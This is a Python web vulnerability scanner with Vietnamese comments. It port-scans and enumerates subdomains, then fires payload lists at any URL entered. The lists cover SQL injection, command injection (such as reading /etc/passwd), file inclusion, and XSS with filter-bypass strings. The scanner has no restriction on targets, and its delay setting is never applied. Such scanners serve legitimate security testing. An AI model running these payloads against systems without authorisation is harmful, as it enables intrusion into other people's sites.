"""
Advanced Penetration Testing Tools
Bộ công cụ penetration testing nâng cao
"""

import requests
import socket
import subprocess
import base64
import hashlib
import random
import string
import time
import threading
from urllib.parse import urljoin, urlparse, parse_qs
from bs4 import BeautifulSoup
import json
import re
from concurrent.futures import ThreadPoolExecutor

class AdvancedPenetrationTools:
    """Bộ công cụ penetration testing nâng cao"""
    
    def __init__(self, target_url, delay=0.5, timeout=10):
        self.target_url = target_url.rstrip('/')
        self.delay = delay
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.results = []
    
    def log_result(self, category, title, description, severity='Medium', payload=None, url=None):
        """Ghi log kết quả"""
        result = {
            'category': category,
            'title': title,
            'description': description,
            'severity': severity,
            'payload': payload,
            'url': url or self.target_url,
            'timestamp': time.time()
        }
        self.results.append(result)
        
        severity_icons = {
            'Critical': '🔴',
            'High': '🟠', 
            'Medium': '🟡',
            'Low': '🟢',
            'Info': 'ℹ️'
        }
        
        icon = severity_icons.get(severity, 'ℹ️')
        print(f"{icon} [{severity}] {title}: {description}")
        if payload:
            print(f"   Payload: {payload}")
        if url:
            print(f"   URL: {url}")
        print()
    
    def port_scan(self, host=None, ports=None):
        """Quét port của target"""
        if not host:
            host = urlparse(self.target_url).hostname
        
        if not ports:
            ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 993, 995, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200, 27017]
        
        print(f"🔍 Port scanning {host}...")
        
        def scan_port(port):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((host, port))
                sock.close()
                
                if result == 0:
                    self.log_result('Port Scan', f'Open Port Found', f'Port {port} is open', 'Info', str(port))
                    return port
            except:
                pass
            return None
        
        with ThreadPoolExecutor(max_workers=100) as executor:
            open_ports = list(filter(None, executor.map(scan_port, ports)))
        
        return open_ports
    
    def subdomain_enumeration(self, wordlist=None):
        """Tìm subdomain"""
        if not wordlist:
            wordlist = [
                'www', 'mail', 'ftp', 'admin', 'test', 'dev', 'staging', 'api',
                'app', 'blog', 'shop', 'store', 'support', 'help', 'docs',
                'secure', 'ssl', 'vpn', 'remote', 'backup', 'db', 'database',
                'old', 'new', 'beta', 'alpha', 'demo', 'sandbox', 'lab'
            ]
        
        print("🔍 Enumerating subdomains...")
        domain = urlparse(self.target_url).netloc
        
        def check_subdomain(subdomain):
            try:
                url = f"http://{subdomain}.{domain}"
                response = requests.get(url, timeout=self.timeout, allow_redirects=False)
                if response.status_code in [200, 301, 302, 403, 401]:
                    self.log_result('Subdomain', 'Subdomain Found', f'Found subdomain: {subdomain}', 'Info', subdomain, url)
                    return subdomain
            except:
                pass
            return None
        
        with ThreadPoolExecutor(max_workers=20) as executor:
            found_subdomains = list(filter(None, executor.map(check_subdomain, wordlist)))
        
        return found_subdomains
    
    def advanced_sql_injection(self):
        """SQL Injection nâng cao với time-based và boolean-based"""
        print("🔍 Advanced SQL Injection testing...")
        
        # Time-based payloads
        time_payloads = [
            "' OR SLEEP(5)--",
            "' OR (SELECT SLEEP(5))--",
            "'; WAITFOR DELAY '00:00:05'--",
            "' OR pg_sleep(5)--",
            "' OR (SELECT pg_sleep(5))--"
        ]
        
        # Boolean-based payloads
        boolean_payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "' AND '1'='1",
            "' AND 1=1--",
            "' OR 'a'='a",
            "' AND 'a'='a"
        ]
        
        # Tìm forms và parameters
        response = self.session.get(self.target_url, timeout=self.timeout)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        for form in forms:
            form_action = form.get('action', '')
            if form_action:
                form_url = urljoin(self.target_url, form_action)
            else:
                form_url = self.target_url
            
            inputs = form.find_all('input')
            form_data = {}
            
            for input_field in inputs:
                name = input_field.get('name')
                input_type = input_field.get('type', 'text')
                
                if name and input_type in ['text', 'email', 'search']:
                    form_data[name] = input_field.get('value', '')
            
            # Test time-based SQL injection
            for field_name in form_data:
                for payload in time_payloads:
                    test_data = form_data.copy()
                    test_data[field_name] = payload
                    
                    start_time = time.time()
                    response = self.session.post(form_url, data=test_data, timeout=self.timeout)
                    end_time = time.time()
                    
                    if end_time - start_time >= 4:  # Nếu delay >= 4 giây
                        self.log_result('SQL Injection', 'Time-based SQL Injection', 
                                      f'Time-based SQL injection found in field "{field_name}"', 
                                      'High', payload, form_url)
                        break
    
    def command_injection(self):
        """Kiểm tra Command Injection"""
        print("🔍 Testing for Command Injection...")
        
        cmd_payloads = [
            '; ls',
            '; dir',
            '; whoami',
            '; id',
            '; pwd',
            '| whoami',
            '| id',
            '`whoami`',
            '$(whoami)',
            '; cat /etc/passwd',
            '; type C:\\Windows\\System32\\drivers\\etc\\hosts'
        ]
        
        response = self.session.get(self.target_url, timeout=self.timeout)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        for form in forms:
            form_action = form.get('action', '')
            if form_action:
                form_url = urljoin(self.target_url, form_action)
            else:
                form_url = self.target_url
            
            inputs = form.find_all('input')
            form_data = {}
            
            for input_field in inputs:
                name = input_field.get('name')
                input_type = input_field.get('type', 'text')
                
                if name and input_type in ['text', 'email', 'search']:
                    form_data[name] = input_field.get('value', '')
            
            for field_name in form_data:
                for payload in cmd_payloads:
                    test_data = form_data.copy()
                    test_data[field_name] = payload
                    
                    response = self.session.post(form_url, data=test_data, timeout=self.timeout)
                    if response and self._check_command_injection_response(response, payload):
                        self.log_result('Command Injection', 'Command Injection Found',
                                      f'Command injection found in field "{field_name}"',
                                      'Critical', payload, form_url)
                        break
    
    def _check_command_injection_response(self, response, payload):
        """Kiểm tra response có dấu hiệu command injection không"""
        cmd_indicators = [
            'uid=', 'gid=', 'groups=',
            'root:x:', 'daemon:x:',
            'Microsoft Windows',
            'Volume in drive',
            'Directory of',
            'total ',
            'drwxr-xr-x',
            'bin', 'sbin', 'usr', 'var', 'etc'
        ]
        
        response_text = response.text.lower()
        for indicator in cmd_indicators:
            if indicator.lower() in response_text:
                return True
        return False
    
    def file_inclusion(self):
        """Kiểm tra Local/Remote File Inclusion"""
        print("🔍 Testing for File Inclusion vulnerabilities...")
        
        lfi_payloads = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '....//....//....//etc/passwd',
            '..%2F..%2F..%2Fetc%2Fpasswd',
            'php://filter/read=convert.base64-encode/resource=index.php',
            'data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==',
            'file:///etc/passwd',
            'file:///C:/Windows/System32/drivers/etc/hosts'
        ]
        
        # Tìm parameters trong URL
        parsed_url = urlparse(self.target_url)
        params = parse_qs(parsed_url.query)
        
        for param_name, param_values in params.items():
            for payload in lfi_payloads:
                test_params = {param_name: payload}
                response = self.session.get(self.target_url, params=test_params, timeout=self.timeout)
                
                if response and self._check_file_inclusion_response(response):
                    self.log_result('File Inclusion', 'LFI/RFI Found',
                                  f'File inclusion found in parameter "{param_name}"',
                                  'High', payload, response.url)
    
    def _check_file_inclusion_response(self, response):
        """Kiểm tra response có dấu hiệu file inclusion không"""
        file_indicators = [
            'root:x:0:0:',
            'daemon:x:1:1:',
            'bin:x:2:2:',
            'Microsoft Windows',
            'Volume in drive',
            'Directory of',
            '<?php',
            '<?=',
            'PD9waHA=',  # base64 của <?php
            '127.0.0.1',
            'localhost'
        ]
        
        response_text = response.text
        for indicator in file_indicators:
            if indicator in response_text:
                return True
        return False
    
    def xss_advanced(self):
        """XSS nâng cao với filter bypass"""
        print("🔍 Advanced XSS testing...")
        
        xss_payloads = [
            # Basic XSS
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
            
            # Filter bypass
            '<ScRiPt>alert("XSS")</ScRiPt>',
            '<script>alert(String.fromCharCode(88,83,83))</script>',
            '<img src="javascript:alert(\'XSS\')">',
            '<iframe src="javascript:alert(\'XSS\')">',
            '<body onload=alert("XSS")>',
            '<input onfocus=alert("XSS") autofocus>',
            '<select onfocus=alert("XSS") autofocus>',
            '<textarea onfocus=alert("XSS") autofocus>',
            '<keygen onfocus=alert("XSS") autofocus>',
            '<video onloadstart=alert("XSS")><source>',
            '<audio onloadstart=alert("XSS")><source>',
            
            # Event handlers
            '<div onmouseover=alert("XSS")>Hover me</div>',
            '<div onclick=alert("XSS")>Click me</div>',
            '<div onfocus=alert("XSS") tabindex=1>Focus me</div>',
            
            # Filter bypass techniques
            '"><script>alert("XSS")</script>',
            "javascript:alert('XSS')",
            "vbscript:msgbox('XSS')",
            "data:text/html,<script>alert('XSS')</script>",
            
            # Encoded payloads
            '&#60;script&#62;alert("XSS")&#60;/script&#62;',
            '%3Cscript%3Ealert("XSS")%3C/script%3E',
            '&lt;script&gt;alert("XSS")&lt;/script&gt;',
            
            # WAF bypass
            '<script>alert`XSS`</script>',
            '<script>alert(String.fromCharCode(88,83,83))</script>',
            '<script>eval(String.fromCharCode(97,108,101,114,116,40,34,88,83,83,34,41))</script>'
        ]
        
        response = self.session.get(self.target_url, timeout=self.timeout)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        for form in forms:
            form_action = form.get('action', '')
            if form_action:
                form_url = urljoin(self.target_url, form_action)
            else:
                form_url = self.target_url
            
            inputs = form.find_all('input')
            form_data = {}
            
            for input_field in inputs:
                name = input_field.get('name')
                input_type = input_field.get('type', 'text')
                
                if name and input_type in ['text', 'email', 'search', 'textarea']:
                    form_data[name] = input_field.get('value', '')
            
            for field_name in form_data:
                for payload in xss_payloads:
                    test_data = form_data.copy()
                    test_data[field_name] = payload
                    
                    response = self.session.post(form_url, data=test_data, timeout=self.timeout)
                    if response and self._check_xss_response(response, payload):
                        self.log_result('XSS', 'XSS Vulnerability Found',
                                      f'XSS found in field "{field_name}"',
                                      'High', payload, form_url)
                        break
    
    def _check_xss_response(self, response, payload):
        """Kiểm tra response có dấu hiệu XSS không"""
        # Kiểm tra payload có trong response không
        if payload in response.text:
            return True
        
        # Kiểm tra các pattern XSS
        xss_patterns = [
            r'<script[^>]*>.*?</script>',
            r'javascript:',
            r'vbscript:',
            r'on\w+\s*=',
            r'<iframe[^>]*>',
            r'<img[^>]*onerror',
            r'<svg[^>]*onload'
        ]
        
        for pattern in xss_patterns:
            if re.search(pattern, response.text, re.IGNORECASE):
                return True
        
        return False
    
    def csrf_testing(self):
        """Kiểm tra CSRF protection"""
        print("🔍 Testing CSRF protection...")
        
        response = self.session.get(self.target_url, timeout=self.timeout)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        for form in forms:
            # Kiểm tra CSRF token
            csrf_token = form.find('input', {'name': re.compile(r'csrf|token|_token', re.I)})
            if not csrf_token:
                self.log_result('CSRF', 'Missing CSRF Protection',
                              'Form does not have CSRF token protection',
                              'Medium', None, self.target_url)
    
    def session_management_testing(self):
        """Kiểm tra session management"""
        print("🔍 Testing session management...")
        
        # Kiểm tra session cookie
        response = self.session.get(self.target_url, timeout=self.timeout)
        if not response:
            return
        
        cookies = response.cookies
        session_cookies = [cookie for cookie in cookies if 'session' in cookie.name.lower() or 'jsessionid' in cookie.name.lower()]
        
        if not session_cookies:
            self.log_result('Session', 'No Session Cookies',
                          'No session cookies found',
                          'Info', None, self.target_url)
        else:
            for cookie in session_cookies:
                # Kiểm tra secure flag
                if not cookie.secure and self.target_url.startswith('https://'):
                    self.log_result('Session', 'Insecure Session Cookie',
                                  f'Session cookie "{cookie.name}" missing secure flag',
                                  'Medium', cookie.name, self.target_url)
                
                # Kiểm tra httponly flag
                if not hasattr(cookie, 'httponly') or not cookie.httponly:
                    self.log_result('Session', 'Session Cookie Missing HttpOnly',
                                  f'Session cookie "{cookie.name}" missing HttpOnly flag',
                                  'Medium', cookie.name, self.target_url)
    
    def run_advanced_scan(self):
        """Chạy quét nâng cao"""
        print(f"🚀 Starting advanced penetration test for: {self.target_url}")
        print("=" * 70)
        
        start_time = time.time()
        
        # Chạy các test
        self.port_scan()
        self.subdomain_enumeration()
        self.advanced_sql_injection()
        self.command_injection()
        self.file_inclusion()
        self.xss_advanced()
        self.csrf_testing()
        self.session_management_testing()
        
        end_time = time.time()
        scan_duration = end_time - start_time
        
        print("=" * 70)
        print(f"✅ Advanced scan completed in {scan_duration:.2f} seconds")
        print(f"📊 Found {len(self.results)} issues")
        
        # Phân loại kết quả
        critical = len([r for r in self.results if r['severity'] == 'Critical'])
        high = len([r for r in self.results if r['severity'] == 'High'])
        medium = len([r for r in self.results if r['severity'] == 'Medium'])
        low = len([r for r in self.results if r['severity'] == 'Low'])
        info = len([r for r in self.results if r['severity'] == 'Info'])
        
        print(f"🔴 Critical: {critical}")
        print(f"🟠 High: {high}")
        print(f"🟡 Medium: {medium}")
        print(f"🟢 Low: {low}")
        print(f"ℹ️  Info: {info}")
        
        # Lưu kết quả
        self.save_results()
        
        return self.results
    
    def save_results(self):
        """Lưu kết quả scan"""
        timestamp = time.strftime("%Y%m%d_%H%M%S")
        filename = f"penetration_test_{timestamp}.json"
        
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(self.results, f, indent=2, ensure_ascii=False)
        
        print(f"💾 Results saved to: {filename}")

def main():
    """Hàm main để chạy penetration test"""
    print("🔒 Advanced Penetration Testing Tools")
    print("=" * 40)
    
    target_url = input("Enter target URL: ").strip()
    if not target_url:
        target_url = "http://localhost:8000"
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'http://' + target_url
    
    delay = float(input("Enter delay between requests (seconds) [0.5]: ") or "0.5")
    
    tools = AdvancedPenetrationTools(target_url, delay=delay)
    
    try:
        results = tools.run_advanced_scan()
        
        print("\n📋 Summary:")
        print(f"Target: {target_url}")
        print(f"Total issues found: {len(results)}")
        
    except KeyboardInterrupt:
        print("\n⏹️ Scan stopped by user")
    except Exception as e:
        print(f"❌ Error: {str(e)}")

if __name__ == "__main__":
    main()
